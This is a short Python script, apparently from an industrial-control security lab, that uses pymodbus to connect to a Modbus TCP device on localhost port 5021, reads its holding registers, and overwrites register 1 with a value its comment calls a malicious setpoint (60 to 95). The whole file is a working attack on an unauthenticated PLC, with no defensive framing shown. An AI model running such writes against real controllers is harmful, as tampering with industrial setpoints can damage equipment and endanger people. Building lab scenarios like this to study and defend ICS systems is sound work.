# attacker/attack_write.py  -- reads the PLC, then changes the setpoint
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient("127.0.0.1", port=5021)
client.connect()
print("before attack:", client.read_holding_registers(0, 3).registers)
client.write_register(1, 95)   # malicious setpoint: 60 -> 95
print("after attack: ", client.read_holding_registers(0, 3).registers)
client.close()
